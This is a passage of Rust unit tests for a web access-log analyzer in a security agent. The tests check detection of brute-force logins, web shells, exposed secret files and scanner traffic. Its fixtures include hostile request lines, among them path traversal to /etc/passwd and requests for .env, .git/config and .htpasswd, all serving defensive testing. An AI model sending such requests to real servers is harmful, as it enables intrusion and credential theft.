        assert!(v["ips"][0]["paths"].as_array().unwrap().iter().any(|p| p[0].as_str().unwrap().starts_with("[attack:tool] /nikto-test-")), "{v}");
    }

    /// The hash order of the path table is random per instance: repeat with many instances, the mark must always be there
    /// (before: equal counts, the mark was among the 8 sent only by chance)
    #[test]
    fn attack_mark_is_sent_for_every_hash_order() {
        for _ in 0..300 {
            let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
            for i in 0..40 {
                a.feed(&bf_line("GET", &format!("/backup{i}.sql"), 404, 100, "198.51.100.9"), "l");
            }
            a.feed(&bf_line("PUT", "/nikto-test-AbCd1234.html", 404, 100, "198.51.100.9"), "l");
            let Some(Out::Detect(d)) = a.flush(true).into_iter().next() else { panic!("no statistics") };
            let v: serde_json::Value = serde_json::from_str(&d.detail).unwrap();
            let paths = v["ips"][0]["paths"].as_array().unwrap();
            assert_eq!(paths.len(), 8);
            assert!(paths[0][0].as_str().unwrap().starts_with("[attack:tool] /nikto-test-"), "{v}");
        }
    }

    /// m1_att: the statistics carry the number of ALL attack requests of an IP (the 20 remembered / 8 sent paths no longer limit the count);
    /// no field without an attack (output of existing tests unchanged), one request = one count
    #[test]
    fn attack_requests_are_counted_beyond_the_path_limits() {
        // pentest-like load: 40 different attack paths x 25 requests, plus scanner paths without a pattern
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        for round in 0..25 {
            for i in 0..40 {
                a.feed(&bf_line("GET", &format!("/?file=../../../../etc/passwd&x={i}"), 200, 2048, "198.51.100.9"), "l");
            }
            a.feed(&bf_line("GET", &format!("/backup{round}.sql"), 404, 100, "198.51.100.9"), "l");
        }
        a.feed(&bf_line("GET", "/backup.sql", 404, 100, "198.51.100.10"), "l");
        let Some(Out::Detect(d)) = a.flush(true).into_iter().next() else { panic!("no statistics") };
        let v: serde_json::Value = serde_json::from_str(&d.detail).unwrap();
        let ips = v["ips"].as_array().unwrap();
        let attacker = ips.iter().find(|i| i["ip"] == "198.51.100.9").unwrap();
        assert_eq!(attacker["att"].as_u64(), Some(1000));
        assert!(attacker["paths"].as_array().unwrap().len() <= 8);
        let marks: u64 = attacker["paths"].as_array().unwrap().iter().filter(|p| p[0].as_str().unwrap().starts_with("[attack:")).map(|p| p[1].as_u64().unwrap()).sum();
        assert!(marks < 1000, "the sent marks alone undercount ({marks})");
        // an IP that only probes has no field
        let scanner = ips.iter().find(|i| i["ip"] == "198.51.100.10").unwrap();
        assert!(scanner.get("att").is_none());
        // the window starts anew
        a.feed(&bf_line("GET", "/?file=../../../../etc/passwd", 200, 10, "198.51.100.9"), "l");
        let Some(Out::Detect(d)) = a.flush(true).into_iter().next() else { panic!() };
        let v: serde_json::Value = serde_json::from_str(&d.detail).unwrap();
        assert_eq!(v["ips"][0]["att"].as_u64(), Some(1));
    }

    fn bf_line(m: &str, p: &str, st: u16, size: u64, ip: &str) -> Req {
        parse_line(&format!(r#"{ip} - - [10/Dec/2026:12:00:00 +0100] "{m} {p} HTTP/1.1" {st} {size} "-" "Mozilla/5.0""#)).unwrap()
    }

    #[test]
    fn login_attempt_table() {
        let r = |m: &str, p: &str, st: u16| bf_line(m, p, st, 500, "198.51.100.7");
        for (m, p, st, want) in [
            ("POST", "/wp-login.php", 200, true), ("POST", "/blog/wp-login.php", 302, true), ("POST", "/xmlrpc.php", 200, true), ("POST", "/api/oauth/token", 400, true),
            ("POST", "/login", 302, true), ("POST", "/index.php/login", 200, true), ("POST", "/user/login", 200, true), ("POST", "/typo3/login", 200, true),
            ("POST", "/administrator/index.php", 303, true), ("POST", "/administrator/", 200, true), ("POST", "/admin", 302, true), ("POST", "/admin/admin/index/index/", 200, true), ("GET", "/admin/admin/index/index/", 200, false),
            ("POST", "/rest/V1/integration/admin/token", 401, true), ("POST", "/account/login", 200, true), ("GET", "/remote.php/dav/", 401, true),
            ("PROPFIND", "/remote.php/webdav/", 401, true), ("GET", "/remote.php/dav/files/x/", 429, true), ("GET", "/remote.php/dav/", 403, false),
            ("GET", "/wp-login.php", 200, false), ("GET", "/login", 200, false), ("POST", "/wp-login.php", 404, false), ("POST", "/login", 404, false),
            ("GET", "/remote.php/dav/", 200, false), ("POST", "/wp-login.php?action=lostpassword", 200, false),
            ("POST", "/administrator/index.php?option=com_content&layout=edit&id=5", 303, false), ("POST", "/contact", 200, false), ("POST", "/blog/login-help", 200, false),
        ] {
            assert_eq!(login_attempt(&r(m, p, st)).is_some(), want, "{m} {p} {st}");
        }
        // a multicall answer (one fault per password) is a series by itself, a small answer is one attempt
        assert_eq!(login_attempt(&bf_line("POST", "/xmlrpc.php", 200, 12_000, "198.51.100.7")), Some(BF_MIN));
        assert_eq!(login_attempt(&bf_line("POST", "/xmlrpc.php", 200, 600, "198.51.100.7")), Some(1));
    }

    fn bf_marks(a: &mut Analyzer) -> Vec<(String, u64)> {
        let mut out = Vec::new();
        for o in a.flush(true) {
            if let Out::Detect(d) = o {
                let v: serde_json::Value = serde_json::from_str(&d.detail).unwrap();
                for ip in v["ips"].as_array().unwrap() {
                    for p in ip["paths"].as_array().unwrap() {
                        if let Some(rest) = p[0].as_str().unwrap().strip_prefix("[attack:bruteforce] ") {
                            out.push((format!("{}|{rest}", ip["ip"].as_str().unwrap()), p[1].as_u64().unwrap()));
                        }
                    }
                }
            }
        }
        out
    }

    #[test]
    fn login_bruteforce_is_marked_once_per_ip() {
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        for _ in 0..(BF_MIN - 1) {
            a.feed(&bf_line("POST", "/user/login", 200, 5000, "198.51.100.7"), "l");
        }
        assert!(bf_marks(&mut a).is_empty(), "below the threshold");
        for _ in 0..40 {
            a.feed(&bf_line("POST", "/user/login", 200, 5000, "198.51.100.7"), "l");
        }
        assert!(a.probes_urgent && !a.probes_sure, "reported soon, no web-scanner measure");
        let m = bf_marks(&mut a);
        assert_eq!(m, vec![("198.51.100.7|/user/login".to_string(), u64::from(BF_MIN))], "once, not for every request after it");
        for _ in 0..40 {
            a.feed(&bf_line("POST", "/user/login", 200, 5000, "198.51.100.7"), "l");
        }
        assert!(bf_marks(&mut a).is_empty(), "the IP is quiet for an hour");
        // other IPs are counted on their own; page views and a normal user logging in twice are no series
        for _ in 0..30 {
            a.feed(&bf_line("GET", "/user/login", 200, 5000, "198.51.100.8"), "l");
        }
        for _ in 0..3 {
            a.feed(&bf_line("POST", "/user/login", 303, 0, "198.51.100.9"), "l");
        }
        assert!(bf_marks(&mut a).is_empty());
        // a single multicall request
        a.feed(&bf_line("POST", "/xmlrpc.php", 200, 15_000, "198.51.100.10"), "l");
        assert_eq!(bf_marks(&mut a).len(), 1);
    }

    #[test]
    fn login_bruteforce_memory_is_bounded() {
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        for i in 0..(BF_MAX_IPS + 500) {
            a.feed(&bf_line("POST", "/login", 302, 0, &format!("203.0.{}.{}", i / 250, i % 250)), "l");
        }
        assert!(a.bf.len() <= BF_MAX_IPS);
    }

    #[test]
    fn webshell_access_and_dedupe() {
        let recent = Arc::new(RecentPhp::default());
        recent.note("/var/www/blog/wp-content/uploads/2026/11/x.php", "php-fpm8.2");
        recent.note("/var/www/blog/readme.txt", "vim"); // not a PHP file
        let mut a = Analyzer::new(recent.clone());
        let r = parse_line(COMBINED).unwrap();
        let out = a.feed(&r, "nginx/access.log");
        let d: Vec<_> = out.iter().filter_map(|o| if let Out::Detect(d) = o { Some(d) } else { None }).collect();
        assert_eq!(d.len(), 1);
        assert_eq!((d[0].rule.as_str(), d[0].severity.as_str()), ("web_new_php_accessed", "critical")); // by the web server
        assert!(d[0].detail.contains("/var/www/blog/wp-content/uploads/2026/11/x.php"));
        assert!(a.feed(&r, "nginx/access.log").is_empty()); // same IP + file: once per hour
        // 404 on the same file: nothing
        let mut r404 = r.clone();
        r404.status = 404;
        r404.ip = "198.51.100.2".into();
        assert!(a.feed(&r404, "x").is_empty());
    }

    fn php_get(path: &str, ip: &str) -> Req {
        parse_line(&format!(r#"{ip} - - [16/Nov/2026:14:52:38 +0100] "GET {path} HTTP/1.1" 200 5000 "-" "x""#)).unwrap()
    }
    fn detects(a: &mut Analyzer, r: &Req) -> Vec<(String, String)> {
        a.feed(r, "l").into_iter().filter_map(|o| if let Out::Detect(d) = o { Some((d.rule, d.severity)) } else { None }).collect()
    }

    #[test]
    fn core_update_is_no_web_shell_but_upload_shell_stays_sharp() {
        // review N1: a core update recreates wp-login.php/index.php (and many files); visitors request them afterwards
        let recent = Arc::new(RecentPhp::default());
        recent.note("/var/www/blog/wp-login.php", "php-fpm8.2");
        recent.note("/var/www/blog/index.php", "php-fpm8.2");
        recent.note("/var/www/blog/wp-content/plugins/foo/index.php", "php-fpm8.2");
        for i in 0..40 {
            recent.note(&format!("/var/www/blog/wp-includes/file{i}.php"), "php-fpm8.2");
        }
        recent.note("/var/www/blog/wp-content/uploads/2026/12/shell.php", "php-fpm8.2");
        let mut a = Analyzer::new(recent.clone());
        a.roots = vec!["/var/www/blog".to_string()];
        assert!(detects(&mut a, &php_get("/wp-login.php", "198.51.100.20")).is_empty(), "core update, visitor");
        assert!(detects(&mut a, &php_get("/index.php", "198.51.100.21")).is_empty(), "core update, visitor");
        assert!(detects(&mut a, &php_get("/wp-includes/file3.php", "198.51.100.22")).is_empty(), "part of the update");
        // exact path: /index.php is not the plugin's index.php
        assert!(detects(&mut a, &php_get("/index.php", "198.51.100.23")).is_empty());
        // the real web shell in the upload folder
        let d = detects(&mut a, &php_get("/wp-content/uploads/2026/12/shell.php", "198.51.100.24"));
        assert_eq!(d, vec![("web_new_php_accessed".to_string(), "critical".to_string())]);
        // unknown webroots: a standard name is never "new" (cannot be verified), the upload shell stays
        let mut b = Analyzer::new(recent.clone());
        assert!(detects(&mut b, &php_get("/wp-login.php", "198.51.100.25")).is_empty());
        assert_eq!(detects(&mut b, &php_get("/wp-content/uploads/2026/12/shell.php", "198.51.100.26")).len(), 1);
    }

    #[test]
    fn single_new_plugin_file_is_found_by_its_exact_path_only() {
        let recent = Arc::new(RecentPhp::default());
        recent.note("/var/www/blog/wp-content/plugins/foo/run.php", "php-fpm8.2");
        let mut a = Analyzer::new(recent.clone());
        a.roots = vec!["/var/www/blog".to_string()];
        assert_eq!(detects(&mut a, &php_get("/wp-content/plugins/foo/run.php", "198.51.100.30")).len(), 1);
        // the same ending under another path or another site is not the file
        assert!(detects(&mut a, &php_get("/run.php", "198.51.100.31")).is_empty());
        assert!(detects(&mut a, &php_get("/foo/run.php", "198.51.100.32")).is_empty());
        // a single new index.php in a plugin (no mass change) is still found by its exact path
        recent.note("/var/www/blog/wp-content/plugins/bar/index.php", "php-fpm8.2");
        assert_eq!(detects(&mut a, &php_get("/wp-content/plugins/bar/index.php", "198.51.100.33")).len(), 1);
    }

    #[test]
    fn xmlrpc_single_wrong_logins_count_but_not_for_real_clients() {
        // review N6: wp.getUsersBlogs with a wrong password = HTTP 200 and a small fault XML
        let x = |ip: &str, size: u32| parse_line(&format!(r#"{ip} - - [16/Nov/2026:14:52:38 +0100] "POST /xmlrpc.php HTTP/1.1" 200 {size} "-" "x""#)).unwrap();
        let fails = |outs: Vec<Out>| -> u32 { outs.into_iter().filter_map(|o| if let Out::Login(l) = o { Some(l) } else { None }).filter(|l| !l.success).map(|l| l.count).sum() };
        let mut o = Vec::new();
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        for _ in 0..25 {
            o.extend(a.feed(&x("198.51.100.50", 412), "l"));
        }
        o.extend(a.flush(true));
        assert_eq!(fails(std::mem::take(&mut o)), 25, "brute force through xmlrpc is still seen");
        // an app/Jetpack gets other answers (successful calls) in between: its small answers never count
        let mut b = Analyzer::new(Arc::new(RecentPhp::default()));
        o.extend(b.feed(&x("198.51.100.51", 1800), "l"));
        for _ in 0..25 {
            o.extend(b.feed(&x("198.51.100.51", 412), "l"));
        }
        o.extend(b.flush(true));
        assert_eq!(fails(std::mem::take(&mut o)), 0);
        // other sizes (tiny pingback answers, mid-sized lists) are no fault answers
        let mut c = Analyzer::new(Arc::new(RecentPhp::default()));
        for _ in 0..25 {
            o.extend(c.feed(&x("198.51.100.52", 190), "l"));
            o.extend(c.feed(&x("198.51.100.52", 3000), "l"));
        }
        o.extend(c.flush(true));
        assert_eq!(fails(std::mem::take(&mut o)), 0);
    }

    #[test]
    fn status_pages_only_with_module_and_not_fallback() {
        let root = std::env::temp_dir().join(format!("si-{}", std::process::id()));
        std::fs::create_dir_all(&root).unwrap();
        let line = |p: &str, sz: u32| parse_line(&format!(r#"91.92.93.30 - - [16/Nov/2026:14:52:38 +0100] "GET {p} HTTP/1.1" 200 {sz} "-" "x""#)).unwrap();
        // Real case: mod_info not loaded, app behind a proxy serves its page everywhere
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        a.roots = vec![root.to_string_lossy().into_owned()];
        a.handlers = (true, false);
        assert!(a.feed(&line("/server-info", 2779), "l").is_empty());
        // mod_status loaded, but the response is as large as the fallback page before (/sendgrid.env)
        assert!(a.feed(&line("/sendgrid.env", 2776), "l").is_empty());
        assert!(a.feed(&line("/server-status", 2779), "l").is_empty());
        // real status page: module loaded, different size → alarm
        let mut b = Analyzer::new(Arc::new(RecentPhp::default()));
        b.roots = a.roots.clone();
        b.handlers = (true, true);
        assert!(matches!(&b.feed(&line("/server-status", 9120), "l")[..], [Out::Detect(d)] if d.severity == "high"));
        std::fs::remove_dir_all(&root).ok();
    }

    #[test]
    fn post_to_upload_and_sensitive() {
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        let p = parse_line(r#"203.0.113.9 - - [15/Nov/2026:10:00:00 +0100] "POST /images/cache/a.php HTTP/1.1" 200 33 "-" "x""#).unwrap();
        assert!(matches!(&a.feed(&p, "l")[..], [Out::Detect(d)] if d.rule == "web_post_php_upload_dir"));
        let e = parse_line(r#"203.0.113.9 - - [15/Nov/2026:10:00:00 +0100] "GET /.env HTTP/1.1" 200 900 "-" "x""#).unwrap();
        // webroot unknown: report, but only "medium"
        assert!(matches!(&a.feed(&e, "l")[..], [Out::Detect(d)] if d.rule == "web_sensitive_file_served" && d.severity == "medium"));
        // webroot known: only if the file exists, then with path
        let root = std::env::temp_dir().join(format!("wr-{}", std::process::id()));
        std::fs::create_dir_all(root.join(".git")).unwrap();
        std::fs::write(root.join(".git/config"), "[core]").unwrap();
        let mut b = Analyzer::new(Arc::new(RecentPhp::default()));
        b.roots = vec![root.to_string_lossy().into_owned()];
        assert!(b.feed(&e, "l").is_empty()); // .env does not exist → home page as fallback, no alarm
        let g = parse_line(r#"203.0.113.9 - - [15/Nov/2026:10:00:00 +0100] "GET /.git/config HTTP/1.1" 200 6 "-" "x""#).unwrap();
        let out = b.feed(&g, "nginx/access.log");
        assert!(matches!(&out[..], [Out::Detect(d)] if d.severity == "high" && d.detail.contains("/.git/config (6 bytes)")));
        // domain from the configuration + directory in the evidence
        let mut c = Analyzer::new(Arc::new(RecentPhp::default()));
        c.set_sites(vec![(root.to_string_lossy().into_owned(), "shop.example".into())]);
        let out = c.feed(&g, "nginx/access.log");
        let Out::Detect(d) = &out[0] else { panic!() };
        assert!(d.detail.contains("Website: shop.example (according to the web server configuration)\n"), "{}", d.detail);
        assert!(d.detail.contains(&format!("Directory: {}/.git\n", root.to_string_lossy())), "{}", d.detail);
        let t = parse_line(r#"203.0.113.9 - - [15/Nov/2026:10:00:00 +0100] "GET /../etc/passwd.sql HTTP/1.1" 200 6 "-" "x""#).unwrap();
        assert!(b.feed(&t, "l").is_empty());
        std::fs::remove_dir_all(&root).ok();
        let e404 = parse_line(r#"203.0.113.9 - - [15/Nov/2026:10:00:00 +0100] "GET /.git/config HTTP/1.1" 404 900 "-" "x""#).unwrap();
        assert!(a.feed(&e404, "l").is_empty());
    }

    /// 0.9.18: a catch-all answers a dump address with a 124-byte placeholder and 200 – reported only as "info" (once
    /// per website and size, "possible placeholder"), never as a leak; the real transfer, a compressed one and every
    /// larger partial answer (aborted download) stay "high"; the exposure check of tyrosec is never a placeholder
    #[test]
    fn tiny_answer_for_big_dump_is_no_leak() {
        let root = std::env::temp_dir().join(format!("wr-trunc-{}", std::process::id()));
        std::fs::create_dir_all(&root).unwrap();
        std::fs::write(root.join("db.sql"), vec![b'x'; 100_000]).unwrap();
        std::fs::File::create(root.join("big.sql")).unwrap().set_len(35_000_000).unwrap(); // sparse
        std::fs::write(root.join("small.sql"), vec![b'x'; 300]).unwrap();
        std::fs::write(root.join(".env"), vec![b'x'; 20_000]).unwrap();
        std::fs::create_dir_all(root.join(".git")).unwrap();
        std::fs::write(root.join(".git/config"), vec![b'x'; 8_000]).unwrap();
        std::fs::write(root.join("wp-config.php.bak"), vec![b'x'; 20_000]).unwrap();
        std::fs::write(root.join(".htpasswd"), vec![b'x'; 8_000]).unwrap();
        std::fs::write(root.join("backup.zip"), vec![b'x'; 100_000]).unwrap();
        std::fs::write(root.join("db.sql.gz"), vec![b'x'; 100_000]).unwrap();
        let line = |p: &str, size: u64, ua: &str| parse_line(&format!(r#"203.0.113.7 - - [15/Nov/2026:10:00:00 +0100] "GET {p} HTTP/1.1" 200 {size} "-" "{ua}""#)).unwrap();
        let get = |p: &str, size: u64| line(p, size, "x");
        let new = || {
            let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
            a.roots = vec![root.to_string_lossy().into_owned()];
            a
        };
        let sev = |o: &[Out]| match o {
            [Out::Detect(d)] if d.rule == "web_sensitive_file_served" => d.severity.clone(),
            [] => "none".to_string(),
            _ => "other".to_string(),
        };
        let mut a = new();
        // placeholder: info with the amount served, no leak; the same size again is quiet (learned as fallback size)
        let first = a.feed(&get("/db.sql", 124), "l");
        assert_eq!(sev(&first), "info");
        let Out::Detect(d) = &first[0] else { panic!() };
        assert!(d.detail.contains("Possible placeholder") && d.detail.contains("124 of 100000 bytes"), "{}", d.detail);
        assert!(a.feed(&get("/db.sql", 124), "l").is_empty() && a.feed(&get("/db.sql", 150), "l").is_empty(), "same placeholder size: quiet");
        assert_eq!(sev(&new().feed(&get("/db.sql", 999), "l")), "info", "just under 1 KiB and 1 %: placeholder, but visible");
        // the same address with the full file or a compressed transfer (about 10 %) is a leak
        assert_eq!(sev(&a.feed(&get("/db.sql", 100_000), "l")), "high");
        assert_eq!(sev(&new().feed(&get("/db.sql", 10_000), "l")), "high");
        // aborted download of a 35 MB dump after 300 kB / 64 kB / 1 KiB (all below 1 %) stays a hit
        for sent in [300_000, 65_536, 1024] {
            let out = new().feed(&get("/big.sql", sent), "l");
            assert_eq!(sev(&out), "high", "{sent}");
            let Out::Detect(d) = &out[0] else { panic!() };
            assert!(d.detail.contains(&format!("Only {sent} of 35000000 bytes served")), "{}", d.detail);
        }
        // limits: 1023 bytes of a big file is a placeholder, 1 KiB is not; 1 % of the file or more is no placeholder
        assert_eq!(sev(&new().feed(&get("/big.sql", 1023), "l")), "info");
        assert_eq!(sev(&new().feed(&get("/db.sql", 1000), "l")), "high", "1 % of the file is not below 1 %");
        assert_eq!(sev(&new().feed(&get("/db.sql", 1001), "l")), "high");
        // small file (below 4 KiB): size rule does not apply, unchanged behaviour
        assert_eq!(sev(&new().feed(&get("/small.sql", 124), "l")), "high");
        // log line without a size ("-" → 0 bytes): never reaches the rule
        let none = parse_line(r#"203.0.113.7 - - [15/Nov/2026:10:00:00 +0100] "GET /db.sql HTTP/1.1" 200 - "-" "x""#).unwrap();
        assert!(new().feed(&none, "l").is_empty());
        // the exposure check reads only the first bytes: 124 logged bytes of a 20 KB file are still "really reachable"
        let own = new().feed(&line("/.env", 124, "tyrosec-exposure-check/2.0 (+https://tyrosec.com/en/exposure-check/)"), "l");
        assert_eq!(sev(&own), "high");
        let Out::Detect(d) = &own[0] else { panic!() };
        assert!(d.detail.contains("exposure check"), "{}", d.detail);
        // review 2 F9: the placeholder rule is for dump/archive types only – small, highly sensitive files stay a hit even
        // with a few served bytes (the first lines of a `.env` hold credentials), with the amount served in the detail
        for (path, size) in [("/.env", 20_000), ("/.git/config", 8_000), ("/wp-config.php.bak", 20_000), ("/.htpasswd", 8_000)] {
            for sent in [124, 150, 999] {
                let out = new().feed(&get(path, sent), "l");
                assert_eq!(sev(&out), "high", "{path} {sent}");
                if sent * 100 >= size {
                    continue; // 1 % of the file or more: no "partial" note, still a plain hit
                }
                let Out::Detect(d) = &out[0] else { panic!() };
                assert!(d.detail.contains(&format!("Only {sent} of {size} bytes served")), "{path}: {}", d.detail);
            }
        }
        // archives and dumps of other names stay placeholder candidates
        assert_eq!(sev(&new().feed(&get("/backup.zip", 124), "l")), "info");
        assert_eq!(sev(&new().feed(&get("/db.sql.gz", 124), "l")), "info");
        assert_eq!(sev(&new().feed(&get("/backup.zip", 100_000), "l")), "high");
        assert!(placeholder_candidate("/x/db.SQL") && placeholder_candidate("/backup.zip"));
        for p in ["/.env", "/.env.production", "/.git/config", "/wp-config.php.bak", "/config.php.old", "/.htpasswd", "/phpinfo.php", "/env.txt"] {
            assert!(!placeholder_candidate(p), "{p}");
        }
        std::fs::remove_dir_all(&root).ok();
    }

    #[test]
    fn wordpress_logins_aggregate_and_flush_before_success() {
        let mut a = Analyzer::new(Arc::new(RecentPhp::default()));
        let fail = parse_line(r#"shop.example:443 203.0.113.9 - - [15/Nov/2026:10:00:00 +0100] "POST /wp-login.php HTTP/1.1" 200 4000 "-" "x""#).unwrap();
        // the 10th and 20th attempt go out at once (early send for blocks), the rest stays in the window
        let mut early = Vec::new();
        for _ in 0..30 {
            early.extend(a.feed(&fail, "l").into_iter().filter_map(|o| if let Out::Login(l) = o { Some(l.count) } else { None }));
        }
        assert_eq!(early, vec![10, 10]);
        let ok = parse_line(r#"shop.example:443 203.0.113.9 - - [15/Nov/2026:10:01:00 +0100] "POST /wp-login.php HTTP/1.1" 302 0 "-" "x""#).unwrap();
        assert!(a.feed(&ok, "l").is_empty(), "success only after /wp-admin");
        let dash = parse_line(r#"shop.example:443 203.0.113.9 - - [15/Nov/2026:10:01:01 +0100] "GET /wp-admin/ HTTP/1.1" 200 51234 "-" "x""#).unwrap();
        let out = a.feed(&dash, "l");
        let l: Vec<_> = out.iter().filter_map(|o| if let Out::Login(l) = o { Some(l) } else { None }).collect();
        assert_eq!(l.len(), 2);
        assert_eq!((l[0].success, l[0].count, l[0].service.as_str()), (false, 10, "wordpress"));
        assert!(l[1].success && l[1].user == "shop.example");
        // website redirects everything the same way (302, ~5450 bytes): a 302 on wp-login.php is then not a success
        let mut b = Analyzer::new(Arc::new(RecentPhp::default()));
        let x = parse_line(r#"91.92.93.9 - - [21/Nov/2026:01:49:09 +0100] "POST /xmlrpc.php HTTP/1.1" 302 5451 "-" "x""#).unwrap();
        let w = parse_line(r#"91.92.93.9 - - [21/Nov/2026:01:49:10 +0100] "POST /wp-login.php HTTP/1.1" 302 5450 "-" "x""#).unwrap();
        b.feed(&x, "www_at_access.log");
        b.feed(&w, "www_at_access.log");
        let l: Vec<_> = b.flush(true).into_iter().filter_map(|o| if let Out::Login(l) = o { Some(l) } else { None }).collect();
        assert!(!l.is_empty() && l.iter().all(|l| !l.success), "{l:?}");
        // fresh analyzer (agent just restarted): a 302 with a rendered page is not a login either
        let mut c = Analyzer::new(Arc::new(RecentPhp::default()));
        let w = parse_line(r#"198.51.100.77 - - [27/Nov/2026:02:51:20 +0100] "POST /wp-login.php HTTP/2.0" 302 1383 "-" "x""#).unwrap();
        c.feed(&w, "www_at_access.log");
        let l: Vec<_> = c.flush(true).into_iter().filter_map(|o| if let Out::Login(l) = o { Some(l) } else { None }).collect();
        assert!(!l.is_empty() && l.iter().all(|l| !l.success), "{l:?}");
        // short 302 without body but no dashboard afterwards (redirect plugin on a site without WordPress): attempt, not success
        let mut d = Analyzer::new(Arc::new(RecentPhp::default()));
        let w = parse_line(r#"198.51.100.78 - - [29/Nov/2026:02:51:20 +0100] "POST /wp-login.php HTTP/2.0" 302 0 "-" "x""#).unwrap();
        assert!(d.feed(&w, "l").is_empty());
        let l: Vec<_> = d.flush(true).into_iter().filter_map(|o| if let Out::Login(l) = o { Some(l) } else { None }).collect();
        assert!(!l.is_empty() && l.iter().all(|l| !l.success), "{l:?}");
        // GET on wp-login.php (form) does not count
        let get = parse_line(r#"203.0.113.9 - - [15/Nov/2026:10:00:00 +0100] "GET /wp-login.php HTTP/1.1" 200 4000 "-" "x""#).unwrap();
        assert!(a.feed(&get, "l").is_empty() && !a.flush(true).iter().any(|o| matches!(o, Out::Login(_))));
    }

    #[test]
    fn log_open_refuses_fifo_and_symlinks_in_writable_dirs() {
        use std::os::unix::fs::PermissionsExt;
        let dir = std::env::temp_dir().join(format!("weblog-open-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o777)).unwrap(); // writable by everyone
        let real = dir.join("real.log");
        std::fs::write(&real, "x\n").unwrap();
        assert!(open_log(real.to_str().unwrap()).is_some(), "regular file");
        let secret = std::env::temp_dir().join(format!("weblog-secret-{}", std::process::id()));
        std::fs::write(&secret, "secret\n").unwrap();
        let link = dir.join("access.log");
        std::os::unix::fs::symlink(&secret, &link).unwrap();
        assert!(open_log(link.to_str().unwrap()).is_none(), "symlink in a writable directory");
        let fifo = dir.join("fifo.log");
        let c = std::ffi::CString::new(fifo.to_str().unwrap()).unwrap();
        assert_eq!(unsafe { libc::mkfifo(c.as_ptr(), 0o644) }, 0);
        assert!(open_log(fifo.to_str().unwrap()).is_none(), "FIFO does not block and is rejected");
        std::fs::remove_dir_all(&dir).ok();
        std::fs::remove_file(&secret).ok();
    }

    #[test]
    fn tail_follows_rotation() {
        let dir = std::env::temp_dir().join(format!("weblog-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let p = dir.join("access.log");
        std::fs::write(&p, "old\n").unwrap();
        let mut t = Tail::open(p.to_str().unwrap()).unwrap();
        use std::io::Write;
        std::fs::OpenOptions::new().append(true).open(&p).unwrap().write_all(b"one\ntw").unwrap();
        assert_eq!(t.lines(), vec!["one"]);
        std::fs::OpenOptions::new().append(true).open(&p).unwrap().write_all(b"o\n\xff\xfe broken\n").unwrap();
        assert_eq!(t.lines().len(), 2);
        std::fs::rename(&p, dir.join("access.log.1")).unwrap();
        std::fs::write(&p, "new\n").unwrap();
        assert!(t.lines().is_empty()); // detects rotation …
        assert_eq!(t.lines(), vec!["new"]); // … and reads the new file from the start
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn new_archive_download_is_critical() {
        let recent = Arc::new(RecentPhp::default());
        recent.note("/var/www/shop/public/dump-2026.sql.gz", "php-fpm8.2");
        let mut a = Analyzer::new(recent.clone());
        let big = parse_line(r#"203.0.113.9 - - [15/Nov/2026:10:00:00 +0100] "GET /dump-2026.sql.gz HTTP/1.1" 200 52428800 "-" "x""#).unwrap();
        assert!(matches!(&a.feed(&big, "l")[..], [Out::Detect(d)] if d.rule == "web_archive_downloaded" && d.severity == "critical" && d.detail.contains("50 MB")));
        // small response (error page) or an old archive: not this rule
        let small = parse_line(r#"203.0.113.9 - - [15/Nov/2026:10:00:00 +0100] "GET /dump-2026.sql.gz HTTP/1.1" 200 900 "-" "x""#).unwrap();
        assert!(!a.feed(&small, "l").iter().any(|o| matches!(o, Out::Detect(d) if d.rule == "web_archive_downloaded")));
        let other = parse_line(r#"203.0.113.9 - - [15/Nov/2026:10:00:00 +0100] "GET /catalog-2025.zip HTTP/1.1" 200 52428800 "-" "x""#).unwrap();
        assert!(!a.feed(&other, "l").iter().any(|o| matches!(o, Out::Detect(d) if d.rule == "web_archive_downloaded")));
    }

    #[test]
    fn recent_php_persistence() {
        let r = RecentPhp::default();
        r.note("/var/www/a/x.php", "php-fpm");
        r.note("/etc/x.php", "vim"); // not a web directory
        let f = std::env::temp_dir().join(format!("recent-{}.json", std::process::id()));
        r.save(f.to_str().unwrap());
        let r2 = RecentPhp::default();
        r2.load(f.to_str().unwrap());
        assert!(r2.find("/x.php", &[]).is_some());
        assert!(r2.find("/etc/x.php", &[]).is_none());
        let _ = std::fs::remove_file(f);
    }

    #[test]
    fn backend_actions_per_application() {
        let line = |m: &str, t: &str, st: u16| parse_line(&format!(r#"shop.example:443 203.0.113.9 - - [27/Nov/2026:10:00:00 +0100] "{m} {t} HTTP/1.1" {st} 0 "-" "x""#)).unwrap();
        let a = |m: &str, t: &str, st: u16| backend_action(&line(m, t, st)).map(|x| (x.0, x.2));
        assert_eq!(a("POST", "/wp-admin/user-new.php", 302), Some(("web_admin_user_created", "WordPress")));
        assert_eq!(a("POST", "/wp-admin/user-new.php", 200), None, "form with errors");
        assert_eq!(a("GET", "/wp-admin/user-new.php", 200), None);
        assert_eq!(a("POST", "/wp-json/wp/v2/users", 201), Some(("web_admin_user_created", "WordPress")));
        assert_eq!(a("POST", "/wp-json/wp/v2/users", 401), None);
        assert_eq!(a("POST", "/wp-admin/update.php?action=upload-plugin", 200), Some(("web_code_uploaded", "WordPress")));
        assert_eq!(a("POST", "/wp-admin/theme-editor.php", 200), Some(("web_code_uploaded", "WordPress")));
        assert_eq!(a("GET", "/wp-admin/plugins.php?action=activate&plugin=x%2Fx.php&_wpnonce=1", 302), Some(("web_extension_enabled", "WordPress")));
        assert_eq!(a("GET", "/wp-admin/plugins.php?action=deactivate&plugin=x", 302), None);
        assert_eq!(a("POST", "/api/_action/extension/upload", 204), Some(("web_code_uploaded", "Shopware")));
        assert_eq!(a("POST", "/api/_action/extension/activate/plugin/SwagPayPal", 204), Some(("web_extension_enabled", "Shopware")));
        assert_eq!(a("POST", "/api/user", 204), Some(("web_admin_user_created", "Shopware")));
        assert_eq!(a("POST", "/api/search/user", 200), None);
